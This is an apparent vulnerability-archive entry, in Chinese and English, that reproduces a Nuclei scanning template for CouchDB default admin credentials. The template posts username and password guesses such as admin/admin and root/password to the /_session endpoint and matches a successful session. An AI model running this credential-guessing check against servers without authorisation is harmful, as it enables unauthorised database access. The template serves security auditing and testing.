---
title: 'couchdb-default-login: CouchDB - Default Login'
cve: ''
severity: 高危
type: ''
vendor: apache
product: CouchDB
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/couchdb/couchdb-default-login.yaml
biupoc_url: https://poc.biu.life/ti/nzylclcsRYt1rf_Iec8VoxUWgodC1Hcgriq6TtkMhfEQ5j6xmd_MG3DNxz6PD_wB3GCE-nzvlIU0g_fuaQ
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/couchdb/couchdb-default-login.yaml
- https://github.com/Budibase/budibase/discussions/8449
- https://stackoverflow.com/questions/48002693/default-password-of-couchdb-server-fauxton-ui
- https://docs.couchdb.org/en/stable/intro/security.html
- https://s4e.io/tools/couchdb-default-login-scanner
- https://guide.couchdb.org/draft/security.html
- https://forum.communityhealthtoolkit.org/t/recover-couchdb-admin-password/1809
- https://docs.bitnami.com/aws/infrastructure/couchdb/administration/change-admin-password/
---

# couchdb-default-login: CouchDB - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nzylclcsRYt1rf_Iec8VoxUWgodC1Hcgriq6TtkMhfEQ5j6xmd_MG3DNxz6PD_wB3GCE-nzvlIU0g_fuaQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CouchDB
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CouchDB weak admin credentials were discovered.

## PoC

```yaml
id: couchdb-default-login

info:
  name: CouchDB - Default Login
  author: thefoggiest
  severity: high
  description: |
    CouchDB weak admin credentials were discovered.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:apache:couchdb:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 16
    fofa-query: app="APACHE-CouchDB"
    product: couchdb
    vendor: apache
  tags: default-login,couchdb,misconfig,vuln

http:
  - raw:
      - |
        POST /_session HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        name={{username}}&password={{password}}

    payloads:
      username:
        - admin
        - administrator
        - couchdb
        - root
      password:
        - admin
        - test
        - password
        - couchdb
    attack: clusterbomb

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '{"ok":true'
          - '"name":"'
          - '"roles":['
        condition: and

      - type: word
        part: header
        words:
          - application/json
          - AuthSession=
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f5181f8e4acb15683fe2d5ec19f007e0e006c8f30bdbf931534fe727c7eaed5c02202545885951638fa89adfd5303b4a564b2474b8d9e31fa53c565adde966f31a67:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_couchdb-default-login-couchdb-default-login.yaml`](../../pocs/2025/2025_couchdb-default-login-couchdb-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/couchdb/couchdb-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/couchdb/couchdb-default-login.yaml
- https://github.com/Budibase/budibase/discussions/8449
- https://stackoverflow.com/questions/48002693/default-password-of-couchdb-server-fauxton-ui
- https://docs.couchdb.org/en/stable/intro/security.html
- https://s4e.io/tools/couchdb-default-login-scanner
- https://guide.couchdb.org/draft/security.html
- https://forum.communityhealthtoolkit.org/t/recover-couchdb-admin-password/1809
- https://docs.bitnami.com/aws/infrastructure/couchdb/administration/change-admin-password/
